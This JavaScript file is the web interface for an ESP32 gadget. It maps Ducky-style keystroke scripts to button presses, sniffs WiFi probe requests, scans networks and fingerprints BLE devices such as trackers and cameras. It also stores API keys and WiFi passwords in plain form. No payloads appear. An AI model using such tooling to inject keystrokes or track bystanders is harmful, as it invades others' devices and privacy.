// ─── OpenRouter API Key (For AI Agent & Telegram) ───
let OPENROUTER_KEY = localStorage.getItem('gc_openrouter_key') || '';

async function saveOpenRouterApiKey() {
  const k = $('openrouterApiKeyInput')?.value?.trim();
  if (!k) { toast('Enter OpenRouter API key first', 'warn'); return; }
  OPENROUTER_KEY = k;
  localStorage.setItem('gc_openrouter_key', k);
  try {
    await deviceFetch('/saveOpenRouterKey', {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: 'apiKey=' + encodeURIComponent(k)
    });
  } catch (e) {}
  toast('OpenRouter API Key saved to ESP32 Flash ✓');
  if ($('openrouterApiKeyInput')) $('openrouterApiKeyInput').value = '';
}

async function clearOpenRouterApiKey() {
  if (!confirm('Clear OpenRouter API key?')) return;
  OPENROUTER_KEY = '';
  localStorage.removeItem('gc_openrouter_key');
  try {
    await deviceFetch('/saveOpenRouterKey', {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: 'apiKey='
    });
  } catch (e) {}
  toast('OpenRouter Key cleared', 'warn');
}

// ─── Telegram Bot Remote Agent ───
async function saveTelegramConfig() {
  const token = $('tgTokenInput')?.value?.trim() || '';
  const chatId = $('tgChatIdInput')?.value?.trim() || '';
  const enabled = $('tgEnableCheck') ? $('tgEnableCheck').checked : true;

  if (!token && enabled) {
    toast('Enter Telegram Bot Token first', 'warn');
    return;
  }
  if (token) localStorage.setItem('gc_tg_token', token);
  if (chatId) localStorage.setItem('gc_tg_chat_id', chatId);
  localStorage.setItem('gc_tg_enabled', enabled ? '1' : '0');

  try {
    await deviceFetch('/telegram/config', {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: `token=${encodeURIComponent(token)}&chatId=${encodeURIComponent(chatId)}&enabled=${enabled ? '1' : '0'}`
    });
    toast('Telegram settings saved to ESP32 ✓');
  } catch (e) {
    toast('Saved locally (ESP32 offline)', 'warn');
  }
  loadTelegramStatus();
}

async function clearTelegramConfig() {
  if (!confirm('Clear Telegram Bot configuration?')) return;
  if ($('tgTokenInput')) $('tgTokenInput').value = '';
  if ($('tgChatIdInput')) $('tgChatIdInput').value = '';
  localStorage.removeItem('gc_tg_token');
  localStorage.removeItem('gc_tg_chat_id');
  try {
    await deviceFetch('/telegram/config', {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: 'token=&chatId=&enabled=0'
    });
  } catch (e) {}
  toast('Telegram settings cleared', 'warn');
  loadTelegramStatus();
}

async function testTelegramBot() {
  toast('Sending test message to Telegram...', 'info');
  const chatId = $('tgChatIdInput')?.value?.trim() || '';
  try {
    const r = await deviceFetch('/telegram/test', {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: 'chatId=' + encodeURIComponent(chatId)
    });
    const data = await r.json();
    if (data.ok) {
      toast('Test message delivered to Telegram! ✓');
    } else {
      toast('Telegram error: ' + (data.error || 'Check token & chat ID'), 'err');
    }
  } catch (e) {
    toast('Failed to reach device: ' + e.message, 'err');
  }
}

async function loadTelegramStatus() {
  const badge = $('tgStatusBadge');
  if (!badge) return;

  // Fill in inputs from localStorage if empty
  const localTok = localStorage.getItem('gc_tg_token');
  const localChat = localStorage.getItem('gc_tg_chat_id');
  if (localChat && $('tgChatIdInput') && !$('tgChatIdInput').value) {
    $('tgChatIdInput').value = localChat;
  }

  try {
    const r = await deviceFetch('/telegram/status');
    const data = await r.json();
    if (!data.hasToken && !localTok) {
      badge.innerHTML = '<span style="color:#e67e22">No Bot Token set</span>';
    } else if (!data.enabled) {
      badge.innerHTML = '<span style="color:#888">Disabled</span>';
    } else if (data.busy) {
      badge.innerHTML = '<span style="color:#3498db">⚙️ Running Agent Goal...</span>';
    } else {
      let extra = data.chatId ? ` (Chat: ${data.chatId})` : ' (Waiting for /start to pair)';
      badge.innerHTML = `<span style="color:#2ecc71">● Active &amp; Polling</span>${extra}`;
      if (data.chatId && $('tgChatIdInput') && !$('tgChatIdInput').value) {
        $('tgChatIdInput').value = data.chatId;
      }
    }
  } catch (e) {
    badge.innerHTML = '<span style="color:#888">ESP32 Offline</span>';
  }
}

function fetchChatIdFromStatus() {
  loadTelegramStatus();
}

// ─── Themes ───
const THEMES = [
  { id: '',        name: 'Matrix',  rgb: '0,230,57' },
  { id: 'amber',   name: 'Amber',   rgb: '255,176,0' },
  { id: 'ice',     name: 'Ice',     rgb: '34,211,238' },
  { id: 'crimson', name: 'Crimson', rgb: '244,63,94' },
  { id: 'violet',  name: 'Violet',  rgb: '168,130,255' },
  { id: 'light',   name: 'Light',   rgb: '0,168,60' },
];
function _curTheme() { try { return localStorage.getItem('gc_theme') || ''; } catch (e) { return ''; } }
function applyTheme(id) {
  const root = document.documentElement;
  if (id) root.setAttribute('data-theme', id);
  else root.removeAttribute('data-theme');
  try { localStorage.setItem('gc_theme', id); } catch (e) {}
  // Match the mobile browser chrome bar to the theme background.
  const meta = document.querySelector('meta[name="theme-color"]');
  if (meta) meta.setAttribute('content', id === 'light' ? '#eef0f3' : '#050507');
  renderThemeGrid();
}
function renderThemeGrid() {
  const grid = $('themeGrid');
  if (!grid) return;
  const cur = _curTheme();
  grid.innerHTML = THEMES.map(t => {
    const on = (t.id === cur);
    return `<button onclick="applyTheme('${t.id}')" style="display:flex;flex-direction:column;align-items:center;gap:7px;padding:11px 6px;border-radius:12px;cursor:pointer;background:${on ? 'rgba(' + t.rgb + ',0.12)' : 'var(--s2)'};border:1px solid ${on ? 'rgb(' + t.rgb + ')' : 'var(--b1)'};color:var(--white);font-size:0.72rem;font-weight:600;transition:.15s;">`
      + `<span style="width:22px;height:22px;border-radius:50%;background:rgb(${t.rgb});box-shadow:0 0 10px rgba(${t.rgb},0.6);"></span>${t.name}${on ? ' ✓' : ''}</button>`;
  }).join('');
}
function initTheme() {
  const cur = _curTheme();
  if (cur) document.documentElement.setAttribute('data-theme', cur);
  renderThemeGrid();
}
try { initTheme(); } catch (e) {}

// ─── Access Point (device WiFi) config ───
async function loadApConfig() {
  try {
    const d = await deviceGet('/ap/get');
    if (d && typeof d.ssid === 'string' && $('apSsidInput')) $('apSsidInput').value = d.ssid;
    if (d && typeof d.pass === 'string' && $('apPassInput')) $('apPassInput').value = d.pass;
  } catch (e) { /* offline */ }
}
async function saveApConfig() {
  const ssid = $('apSsidInput') ? $('apSsidInput').value.trim() : '';
  const pass = $('apPassInput') ? $('apPassInput').value : '';
  if (ssid.length < 1 || ssid.length > 32) { toast('SSID must be 1–32 characters', 'warn'); return; }
  if (pass.length > 0 && (pass.length < 8 || pass.length > 63)) { toast('Password must be blank or 8–63 characters', 'warn'); return; }
  if (!confirm('Change the device WiFi to "' + ssid + '"?\n\nThe device will REBOOT and you must reconnect to the new network.')) return;
  try {
    await deviceFetch('/ap/set', {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: 'ssid=' + encodeURIComponent(ssid) + '&pass=' + encodeURIComponent(pass)
    }).catch(() => {});
    toast('Saved — rebooting. Reconnect to "' + ssid + '".', 'warn', 8000);
  } catch (e) { toast('Save failed', 'err'); }
}

// ─── BOOT button script mapping ───
const _cap = s => s[0].toUpperCase() + s.slice(1);

// Fetch a file's raw text from the device (mirrors deviceGet but returns text).
async function deviceGetText(path) {
  const url = getProxyUrl(BASE() + path);
  const r = await fetch(url, { cache: 'no-store' });
  return await r.text();
}

// List script files on the SD card: root + one level of sub-directories.
async function listSdScripts() {
  const scripts = [];
  const isScript = n => /\.(txt|ds|ducky)$/i.test(n);
  async function listDir(path) {
    let items;
    try { items = await deviceGet('/fm/list?path=' + encodeURIComponent(path)); }
    catch (e) { return []; }
    if (!Array.isArray(items)) return [];
    for (const it of items) {
      const full = (path === '/' ? '' : path) + '/' + it.name;
      const dir = it.dir || it.type === 'dir';
      if (!dir && isScript(it.name)) scripts.push(full);
    }
    return items;
  }
  const root = await listDir('/');
  for (const it of root) {
    const dir = it.dir || it.type === 'dir';
    if (dir && it.name !== 'button') await listDir('/' + it.name);
  }
  return scripts.sort();
}

function _fillScriptSelect(sel, scripts) {
  if (!sel) return;
  const prev = sel.value;
  sel.innerHTML = '<option value="">— choose a script —</option>' +
    scripts.map(p => `<option value="${p}">${p}</option>`).join('');
  if (prev && scripts.includes(prev)) sel.value = prev;
}

const BTN_SLOTS = ['single', 'double', 'triple', 'long'];
const BTN_META = {
  single: { name: 'Single press', color: '#3b82f6' },
  double: { name: 'Double press', color: '#ef4444' },
  triple: { name: 'Triple press', color: '#22c55e' },
  long:   { name: 'Long press',   color: '#a855f7' },
};

// Fill the script dropdown and render the current assignments list.
async function loadButtonScripts() {
  const scripts = await listSdScripts();
  _fillScriptSelect($('btnScriptSelect'), scripts);
  const list = $('btnAssignList');
  if (!list) return;
  const rows = [];
  for (const slot of BTN_SLOTS) {
    let assigned = false, detail = 'Not set';
    try {
      const d = await deviceGet('/button/get?slot=' + slot);
      const len = (d && d.script) ? d.script.length : 0;
      assigned = len > 0;
      detail = assigned ? ('assigned · ' + len + ' B') : 'Not set';
    } catch (e) { detail = '—'; }
    const m = BTN_META[slot];
    rows.push(
      '<div style="display:flex;align-items:center;gap:10px;background:var(--s2);border:1px solid var(--b1);border-radius:10px;padding:8px 11px;">'
      + '<span style="width:12px;height:12px;border-radius:50%;background:' + m.color + ';box-shadow:0 0 8px ' + m.color + ';flex:0 0 auto;"></span>'
      + '<span style="font-weight:600;font-size:0.8rem;min-width:94px;">' + m.name + '</span>'
      + '<span style="flex:1;font-size:0.74rem;color:' + (assigned ? 'var(--white)' : 'var(--dim2)') + ';">' + detail + '</span>'
      + (assigned ? '<button class="btn btn-danger-sm" style="padding:3px 9px;" onclick="clearButtonScript(\'' + slot + '\')" title="Clear">✕</button>' : '')
      + '</div>'
    );
  }
  list.innerHTML = rows.join('');
}

// Assign the row's chosen script to the row's chosen action (copies content in).
async function assignButtonRow() {
  const slot = $('btnActionSelect') ? $('btnActionSelect').value : '';
  const path = $('btnScriptSelect') ? $('btnScriptSelect').value : '';
  if (!slot) { toast('Choose an action', 'warn'); return; }
  if (!path) { toast('Choose a script first', 'warn'); return; }
  try {
    const content = await deviceGetText('/fm/download?path=' + encodeURIComponent(path));
    await deviceFetch('/button/set', {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: 'slot=' + encodeURIComponent(slot) + '&script=' + encodeURIComponent(content)
    }).catch(() => {});
    toast((BTN_META[slot] ? BTN_META[slot].name : slot) + ' → ' + path, 'ok');
    loadButtonScripts();
  } catch (e) { toast('Assign failed — is the device reachable?', 'err'); }
}

async function clearButtonScript(slot) {
  try {
    await deviceFetch('/button/set', {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: 'slot=' + encodeURIComponent(slot) + '&script='
    }).catch(() => {});
    toast((BTN_META[slot] ? BTN_META[slot].name : slot) + ' cleared', 'warn');
    loadButtonScripts();
  } catch (e) { /* ignore */ }
}

// ── Editor → "Save to Button" menu ──
function toggleBtnMenu(e) {
  if (e) e.stopPropagation();
  const m = $('btnAssignMenu');
  if (m) m.style.display = (m.style.display === 'block') ? 'none' : 'block';
}
function hideBtnMenu() { const m = $('btnAssignMenu'); if (m) m.style.display = 'none'; }
document.addEventListener('click', () => hideBtnMenu());

async function saveToButton(slot) {
  hideBtnMenu();
  const ed = $('editor');
  const script = ed ? ed.value : '';
  if (!script.trim()) { toast('Editor is empty', 'warn'); return; }
  try {
    await deviceFetch('/button/set', {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: 'slot=' + encodeURIComponent(slot) + '&script=' + encodeURIComponent(script)
    }).catch(() => {});
    toast('Current script → ' + (slot === 'single' ? 'Single press (blue)' : 'Double press (red)'), 'ok');
  } catch (e) { toast('Save failed', 'err'); }
}
// Try to load API key from device EEPROM on startup
// The device embeds the key in /aigenerate page as: const SAVED_KEY = "gsk_...";
// Only runs when on the device (HTTP same-origin), not from GitHub Pages (HTTPS)
async function loadApiKeyFromDevice() {
  if (GROQ_KEY) { console.log('[GhostChip] API key already loaded from localStorage'); return; }
  if (location.protocol === 'https:') { console.log('[GhostChip] On HTTPS — skipping device key fetch. Use Settings to enter key.'); return; }
  try {
    const url = getProxyUrl(BASE() + '/aigenerate');
    console.log('[GhostChip] Fetching API key from:', url);
    const r = await fetch(url);
    const html = await r.text();
    const m = html.match(/const\s+SAVED_KEY\s*=\s*"([^"]+)"/);
    if (m && m[1] && m[1].length > 4) {
      GROQ_KEY = m[1];
      localStorage.setItem('gc_groq_key', m[1]);
      console.log('[GhostChip] API key loaded from device ✓');
      toast('API key loaded from device ✓', 'ok', 2000);
    } else {
      console.log('[GhostChip] No SAVED_KEY found in /aigenerate response');
    }
  } catch (e) { console.log('[GhostChip] Device not reachable:', e.message); }
}

// ─── Scan Tabs ───
let _lastWifiNets = [];
let _wifiView = 'list';
let _probeTimer = null;

function switchScan(name) {
  document.querySelectorAll('.scan-panel').forEach(p => p.classList.remove('active'));
  document.querySelectorAll('.seg').forEach(s => s.classList.remove('active'));
  const panel = $('scan-' + name); if (panel) panel.classList.add('active');
  const seg = $('seg-' + name); if (seg) seg.classList.add('active');
  // Probes live inside the WiFi tab — stop sniffing whenever we leave WiFi.
  if (name !== 'wifi' && _probeTimer) stopProbe();
  // Re-apply the WiFi sub-view so its state (and sniffer) stays consistent.
  if (name === 'wifi') setWifiView(_wifiView);
}

// ─── Signal Bars ───
function signalBars(rssi) {
  let lv = rssi >= -55 ? 4 : rssi >= -65 ? 3 : rssi >= -75 ? 2 : rssi >= -85 ? 1 : 0;
  const h = [4, 7, 10, 14];
  return '<div class="net-signal">' + h.map((height, i) =>
    `<span style="height:${height}px" class="${i < lv ? 'lit' : ''}"></span>`
  ).join('') + '</div>';
}

// ─── WiFi Scan (list + spectrum + scanning animation) ───
async function scanWifi() {
  // Scanning always lands you back on a signal view (never the Probes view).
  if (_wifiView === 'probe') _wifiView = 'list';
  const list = $('wifiResults'), spec = $('wifiSpectrum'), anim = $('wifiScanning');
  if (anim) anim.hidden = false;
  if (list) list.hidden = true;
  if (spec) spec.hidden = true;
  try {
    const nets = await deviceGet('/wifi/scan');
    if (anim) anim.hidden = true;
    _lastWifiNets = Array.isArray(nets) ? nets.slice() : [];
    if (!_lastWifiNets.length) {
      setWifiView('list');
      if (list) list.innerHTML = '<div class="empty-state">No networks found</div>';
      toast('No networks', 'warn');
      return;
    }
    _lastWifiNets.sort((a, b) => b.rssi - a.rssi);
    renderWifiList();
    renderWifiSpectrum();
    setWifiView(_wifiView);
    toast('Found ' + _lastWifiNets.length + ' networks');
  } catch (e) {
    if (anim) anim.hidden = true;
    setWifiView('list');
    if (list) list.innerHTML = '<div class="empty-state">Scan failed — check connection</div>';
    toast('WiFi scan failed', 'err');
  }
}

// Small inline vectors (no emoji) for the list/probe rows.
function miniIcon(name, size) {
  const s = size || 15;
  const P = {
    lock:   '<rect x="4.5" y="10.5" width="15" height="10" rx="2"/><path d="M7.5 10.5V7a4.5 4.5 0 0 1 9 0v3.5"/>',
    unlock: '<rect x="4.5" y="10.5" width="15" height="10" rx="2"/><path d="M7.5 10.5V7a4.5 4.5 0 0 1 8.7-1.5"/>',
    wifi:   '<path d="M5 12.5a10 10 0 0 1 14 0M8 15.8a5.3 5.3 0 0 1 8 0"/><circle cx="12" cy="19" r="1.1" fill="currentColor" stroke="none"/>',
    cast:   '<path d="M2 16.1A6 6 0 0 1 7.9 22M2 12.05A10 10 0 0 1 11.95 22M2 8a14 14 0 0 1 14 14"/><circle cx="3" cy="21" r="1.1" fill="currentColor" stroke="none"/>'
  };
  return '<svg class="mini-ic" viewBox="0 0 24 24" width="'+s+'" height="'+s+'" fill="none" stroke="currentColor" stroke-width="1.7" stroke-linecap="round" stroke-linejoin="round">'+(P[name]||P.wifi)+'</svg>';
}

function renderWifiList() {
  const list = $('wifiResults');
  if (!list) return;
  list.innerHTML = _lastWifiNets.map(n => `
    <div class="net-card">
      <div class="net-info">
        <div class="net-ssid">${miniIcon(n.secure ? 'lock' : 'unlock')} ${escHtml(n.ssid || '(hidden)')}</div>
        <div class="net-meta">CH ${n.channel || '?'} · ${n.rssi} dBm · ${n.bssid || ''}</div>
      </div>
      ${signalBars(n.rssi)}
    </div>`).join('');
}

function setWifiView(v) {
  const prev = _wifiView;
  _wifiView = v;
  const idx = { list: 0, spectrum: 1, probe: 2 }[v] || 0;
  const list = $('wifiResults'), spec = $('wifiSpectrum'), probe = $('wifiProbe');
  const scanBtn = $('wifiScanBtn'), anim = $('wifiScanning');
  const pill = document.querySelector('#wifiViewToggle .wv-pill');
  if (list) list.hidden = (v !== 'list');
  if (spec) spec.hidden = (v !== 'spectrum');
  if (probe) probe.hidden = (v !== 'probe');
  // The "Scan 2.4GHz" button + radar belong to the signal views, not Probes.
  if (scanBtn) scanBtn.style.display = (v === 'probe') ? 'none' : '';
  if (anim && v === 'probe') anim.hidden = true;
  ['list', 'spectrum', 'probe'].forEach(k => {
    const b = $('wv-' + k); if (b) b.classList.toggle('on', k === v);
  });
  if (pill) pill.style.transform = 'translateX(' + (idx * 100) + '%)';
  // Start/stop the passive sniffer as you enter/leave the Probes view.
  if (v === 'probe' && !_probeTimer) startProbe();
  else if (v !== 'probe' && prev === 'probe' && _probeTimer) stopProbe();
}

// Classic WiFi-analyzer view: overlapping bell curves per AP across channels 1–13.
function renderWifiSpectrum() {
  const host = $('wifiSpectrum');
  if (!host) return;
  const W = 340, H = 190, x0 = 20, x1 = 324, baseY = 150, topPad = 18;
  const chX = ch => x0 + ((Math.min(Math.max(ch, 1), 13) - 1) / 12) * (x1 - x0);
  const span = (x1 - x0) / 12 * 2; // ±2 channels wide
  const norm = r => { let n = (Math.max(-92, Math.min(-30, r)) + 92) / 62; return n; };
  // grid + channel ticks
  let g = '';
  for (let c = 1; c <= 13; c++) {
    const x = chX(c), major = (c === 1 || c === 6 || c === 11);
    g += `<line x1="${x.toFixed(1)}" y1="${baseY}" x2="${x.toFixed(1)}" y2="${topPad}" stroke="rgba(255,255,255,${major ? .08 : .035})"/>`;
    g += `<text x="${x.toFixed(1)}" y="${baseY + 15}" text-anchor="middle" font-size="9" fill="${major ? 'var(--dim)' : 'var(--dim2)'}" font-family="var(--mono)">${c}</text>`;
  }
  g += `<line x1="${x0}" y1="${baseY}" x2="${x1}" y2="${baseY}" stroke="rgba(255,255,255,.12)"/>`;
  // curves (weakest first so strongest sit on top)
  const nets = _lastWifiNets.slice().sort((a, b) => a.rssi - b.rssi);
  let curves = '', labels = '';
  nets.forEach(n => {
    const ch = n.channel || 1, cx = chX(ch), h = norm(n.rssi) * (baseY - topPad);
    const lx = Math.max(x0, cx - span), rx = Math.min(x1, cx + span), ty = baseY - h;
    curves += `<path d="M ${lx.toFixed(1)} ${baseY} Q ${cx.toFixed(1)} ${(ty - 6).toFixed(1)} ${rx.toFixed(1)} ${baseY} Z" fill="rgba(var(--accentRGB),.10)" stroke="rgb(var(--accentRGB))" stroke-width="1.3" stroke-opacity=".85"/>`;
    const lblX = Math.max(x0 + 28, Math.min(x1 - 28, cx));
    labels += `<text x="${lblX.toFixed(1)}" y="${(ty - 9).toFixed(1)}" text-anchor="middle" font-size="8.5" fill="var(--white)" font-family="var(--font)">${escHtml((n.ssid || '•').slice(0, 10))}</text>`;
  });
  host.innerHTML =
    `<svg viewBox="0 0 ${W} ${H}" width="100%" preserveAspectRatio="xMidYMid meet" style="display:block">${g}${curves}${labels}</svg>` +
    `<div class="spec-caption">2.4 GHz channel map · ${_lastWifiNets.length} APs · peak height = signal strength</div>`;
}

// ─── Probe Analysis (passive probe-request sniffer) ───
async function startProbe() {
  try { await deviceFetch('/probe/start', { method: 'POST' }).catch(() => {}); } catch (e) {}
  toast('Listening for probe requests…');
  if (_probeTimer) clearInterval(_probeTimer);
  pollProbe();
  _probeTimer = setInterval(pollProbe, 1500);
}
async function stopProbe() {
  if (_probeTimer) { clearInterval(_probeTimer); _probeTimer = null; }
  try { await deviceFetch('/probe/stop', { method: 'POST' }).catch(() => {}); } catch (e) {}
}
async function clearProbe() {
  try { await deviceFetch('/probe/clear', { method: 'POST' }).catch(() => {}); } catch (e) {}
  pollProbe();
}
async function pollProbe() {
  try {
    const d = await deviceGet('/probe/list');
    const probes = (d && d.probes) || [];
    const cnt = $('probeCount'); if (cnt) cnt.textContent = probes.length;
    const host = $('probeResults'); if (!host) return;
    if (!probes.length) {
      host.innerHTML = '<div class="empty-state">Listening… no probes captured yet</div>';
      return;
    }
    probes.sort((a, b) => b.count - a.count);
    host.innerHTML = probes.map(p => `
      <div class="net-card">
        <div class="net-info">
          <div class="net-ssid">${p.ssid ? miniIcon('wifi') + ' ' + escHtml(p.ssid) : '<span style="color:var(--dim2)">' + miniIcon('cast') + ' broadcast (any)</span>'}</div>
          <div class="net-meta">${p.mac} · ${p.rssi} dBm · ×${p.count}</div>
        </div>
        ${signalBars(p.rssi)}
      </div>`).join('');
  } catch (e) { /* device busy/unreachable — keep last view */ }
}

// ─── WiFi Settings Scan ───
// ═══════════════════════════════════════════════════
//  WIFI SCANNER
// ═══════════════════════════════════════════════════
async function scanWifiSettings() {
  const list = $('wifiSettingsList');
  list.innerHTML = '<div class="skeleton"></div><div class="skeleton"></div>';
  try {
    const nets = await deviceGet('/wifi/scan');
    list.innerHTML = nets.sort((a, b) => b.rssi - a.rssi).map(n => `
      <div class="net-card" onclick="selectWifi('${(n.ssid || '').replace(/'/g, "\\'")}')">
        <div class="net-info">
          <div class="net-ssid">${n.secure ? '🔒' : '🔓'} ${n.ssid || '(hidden)'}</div>
          <div class="net-meta">${n.rssi} dBm</div>
        </div>
        ${signalBars(n.rssi)}
      </div>
    `).join('');
  } catch (e) { list.innerHTML = ''; toast('Scan failed', 'err'); }
}
function selectWifi(ssid) {
  selectedSsid = ssid;
  $('wifiSelSsid').textContent = ssid;
  $('wifiPassGroup').style.display = 'block';
  $('wifiPassInput').focus();
}
async function connectWifi() {
  if (!selectedSsid) return;
  const pass = $('wifiPassInput').value;
  const connectBtn = document.querySelector('.wifi-connect-btn') || document.querySelector('[onclick="connectWifi()"]');

  try {
    // Optionally auto-save credentials
    const autoSave = $('wifiAutoConnectCheck') && $('wifiAutoConnectCheck').checked;
    if (autoSave) {
      await fmFetchPost('/fm/mkdir?path=%2Fwificonnect').catch(() => {});
      const uploadUrl = fmBase() + '/fm/upload?path=%2Fwificonnect';
      const blob = new Blob([pass], { type: 'text/plain' });
      const file = new File([blob], selectedSsid + '.txt', { type: 'text/plain' });
      const fd = new FormData();
      fd.append('file', file, selectedSsid + '.txt');
      await fetch(uploadUrl, { method: 'POST', body: fd }).catch(() => {});
    }

    // Send connect request (may return opaque response on no-cors)
    await deviceFetch('/wifi/connect', {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: 'ssid=' + encodeURIComponent(selectedSsid) + '&pass=' + encodeURIComponent(pass)
    });

    // Show "Connecting…" while we verify
    toast('Connecting to ' + selectedSsid + '…', 'warn', 14000);
    if (connectBtn) { connectBtn.disabled = true; connectBtn.textContent = 'Connecting…'; }

    // Poll /info to verify actual connection (ESP32 WiFi STA connect takes 3-10 seconds)
    const targetSsid = selectedSsid;
    let connected = false;
    const MAX_POLLS = 8;
    const POLL_INTERVAL_MS = 1500;

    for (let i = 0; i < MAX_POLLS; i++) {
      await new Promise(r => setTimeout(r, POLL_INTERVAL_MS));
      try {
        const info = await deviceGet('/info');
        // Check if device reports being connected to our SSID
        const staSsid = info.sta_ssid || info.ssid || info.connected_ssid || info.wifi_ssid || '';
        const staIp   = info.sta_ip   || info.ip   || info.wifi_ip   || '';
        const staConnected = info.sta_connected !== undefined ? info.sta_connected :
                             info.wifi_connected !== undefined ? info.wifi_connected : null;

        const ssidMatch = staSsid.toLowerCase() === targetSsid.toLowerCase();
        const hasIp = staIp && staIp !== '0.0.0.0' && staIp !== '';
        const confirmedConnected = (ssidMatch && hasIp) ||
                                   (ssidMatch && staConnected === true) ||
                                   (staConnected === true && staSsid !== '');

        if (confirmedConnected) {
          connected = true;
          break;
        }
      } catch (e) {
        // /info might fail mid-reconnect — keep polling
      }
    }

    // Dismiss the "Connecting…" toast by triggering a new one
    if (connected) {
      toast('✓ Connected to ' + targetSsid + '!', 'ok', 4000);
    } else {
      toast('✗ Connection failed — wrong password or timeout', 'err', 5000);
    }

  } catch (e) {
    toast('Connection request failed: ' + e.message, 'err');
  } finally {
    if (connectBtn) { connectBtn.disabled = false; connectBtn.textContent = 'Connect'; }
  }
}

// ─── BLE Scan ───
// ─── BLE device fingerprinting ──────────────────────────────────────────────
// Known-vendor OUI prefixes (public/static MACs only). Heuristic, user-extendable.
const BLE_CAMERA_OUIS = {
  '44:19:b6':'Hikvision','c0:56:e3':'Hikvision','bc:ad:28':'Hikvision','4c:bd:8f':'Hikvision','28:57:be':'Hikvision',
  '3c:ef:8c':'Dahua','90:02:a9':'Dahua','e0:50:8b':'Dahua','bc:32:5f':'Dahua',
  '2c:aa:8e':'Wyze','7c:78:b2':'Wyze','d0:3f:27':'Wyze',
  'ec:71:db':'Reolink','0c:47:c9':'Ring','34:3e:a4':'Ring',
  '18:b4:30':'Nest','64:16:66':'Nest','40:5d:82':'Arlo',
  'b0:95:75':'Tapo','3c:52:a1':'Tapo','10:27:be':'Tapo'
};
// Company-ID (little-endian, as it appears in adv bytes) → vendor
const BLE_COMPANY = {
  '4c00':'Apple','7500':'Samsung','0600':'Microsoft','e000':'Google','5701':'Tile',
  '9900':'Nordic','0a00':'Google','d800':'Fitbit','8701':'Garmin'
};
// Flipper Zero BLE MAC prefixes (STM32WB) — detects even when the device is renamed
const BLE_FLIPPER_OUIS = ['80:e1:26'];

function classifyBle(d) {
  const name = (d.name || '').trim();
  const mfg = (d.mfg || '').toLowerCase();
  const svc = (d.svc || '').toLowerCase();
  const mac = (d.mac || '').toLowerCase();
  const nameL = name.toLowerCase();
  const isPublic = d.atype === 0 || d.atype === '0';     // static/public MAC → OUI is meaningful
  const comp = mfg.slice(0, 4);                           // company id (LE)
  const appleType = (comp === '4c00') ? mfg.slice(4, 6) : '';

  const oui = mac.length >= 8 ? mac.slice(0, 8) : '';

  // 1) Flipper Zero — by advertised name OR by its STM32WB MAC prefix (survives rename)
  if (d.flipper || nameL.includes('flipper') || BLE_FLIPPER_OUIS.includes(oui))
    return { cat:'flipper', label:'Flipper Zero' + (d.flipperColor && d.flipperColor!=='Unknown' ? ' · '+d.flipperColor : ''), threat:'high' };

  // 2) Apple Find My / AirTag  (offline-finding advertisement, type 0x12)
  if (appleType === '12')
    return { cat:'airtag', label:'Apple Find My — AirTag / locator', threat:'warn' };
  if (nameL.includes('airtag')) return { cat:'airtag', label:'AirTag', threat:'warn' };

  // 3) Other trackers
  if (comp === '5701' || svc.includes('feed') || svc.includes('feec') || nameL.includes('tile'))
    return { cat:'tracker', label:'Tile Tracker', threat:'warn' };
  if ((comp === '7500' && svc.includes('fd5a')) || svc.includes('fd5a') || nameL.includes('smarttag') || nameL.includes('smart tag'))
    return { cat:'tracker', label:'Samsung SmartTag', threat:'warn' };
  if (nameL.includes('chipolo')) return { cat:'tracker', label:'Chipolo Tracker', threat:'warn' };

  // 4) Possible hidden camera — OUI match on a STATIC MAC only
  if (isPublic && oui && BLE_CAMERA_OUIS[oui])
    return { cat:'camera', label:'Possible Camera · ' + BLE_CAMERA_OUIS[oui] + ' (OUI)', threat:'high' };

  // 5) Apple / audio / continuity
  if (comp === '4c00') {
    if (appleType === '07') return { cat:'audio', label:'AirPods / Apple audio', threat:'info' };
    if (appleType === '10' || appleType === '0c' || appleType === '05')
      return { cat:'apple', label:'Apple device (iPhone/iPad/Mac)', threat:'info' };
    return { cat:'apple', label:'Apple device', threat:'info' };
  }

  // 6) Google Fast Pair / Eddystone / other vendors
  if (svc.includes('fe2c') || svc.includes('fcf1')) return { cat:'beacon', label:'Google Fast Pair / Find My Device', threat:'info' };
  if (svc.includes('feaa')) return { cat:'beacon', label:'Eddystone Beacon', threat:'info' };
  if (comp === '0600') return { cat:'device', label:'Microsoft device', threat:'info' };
  if (BLE_COMPANY[comp]) return { cat:'device', label:BLE_COMPANY[comp] + ' device', threat:'info' };

  // 7) Named vs anonymous
  if (name) return { cat:'device', label:name, threat:'none' };
  return { cat:'device', label:'Unknown BLE device', threat:'none' };
}

// Inline vector icons per category (no emoji) — stroke = currentColor so chips/cards tint them.
function bleIcon(cat, size) {
  const s = size || 17;
  const P = {
    flipper: '<rect x="3" y="4.5" width="18" height="15" rx="2.2"/><path d="M7 4.5v-2M17 4.5v-2M7 21.5v-2M17 21.5v-2"/><path d="M7 10h4v4H7zM13.5 10.5c1.8 0 1.8 3 0 3"/>',
    camera:  '<path d="M2 7.5h3l1.3-2h7.4L15 7.5h3a2 2 0 0 1 2 2v8a2 2 0 0 1-2 2H4a2 2 0 0 1-2-2v-8a2 2 0 0 1 2-2z"/><circle cx="11" cy="13" r="3.4"/>',
    airtag:  '<circle cx="12" cy="12" r="8.5"/><circle cx="12" cy="12" r="2.6"/><path d="M12 1.5v3.5M12 19v3.5M1.5 12H5M19 12h3.5"/>',
    tracker: '<path d="M20 10.2c0 5.4-8 11.3-8 11.3S4 15.6 4 10.2a8 8 0 0 1 16 0z"/><circle cx="12" cy="10" r="2.8"/>',
    apple:   '<rect x="6" y="2" width="12" height="20" rx="2.6"/><line x1="10.5" y1="18.4" x2="13.5" y2="18.4"/>',
